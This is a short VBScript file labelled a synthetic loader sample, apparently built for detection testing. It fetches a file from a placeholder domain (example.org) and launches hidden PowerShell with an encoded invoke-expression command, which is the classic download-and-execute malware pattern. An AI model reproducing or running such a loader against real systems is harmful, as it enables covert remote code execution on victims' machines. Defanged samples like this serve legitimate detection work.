' Synthetic script loader: no real payload, neutral domains.
Dim sh, http
Set sh = CreateObject("WScript.Shell")
Set http = CreateObject("MSXML2.XMLHTTP")
http.Open "GET", "http://example.org/loader.txt", False
http.Send
sh.Run "powershell -NoP -W Hidden -EncodedCommand SQBFAFgA", 0, False
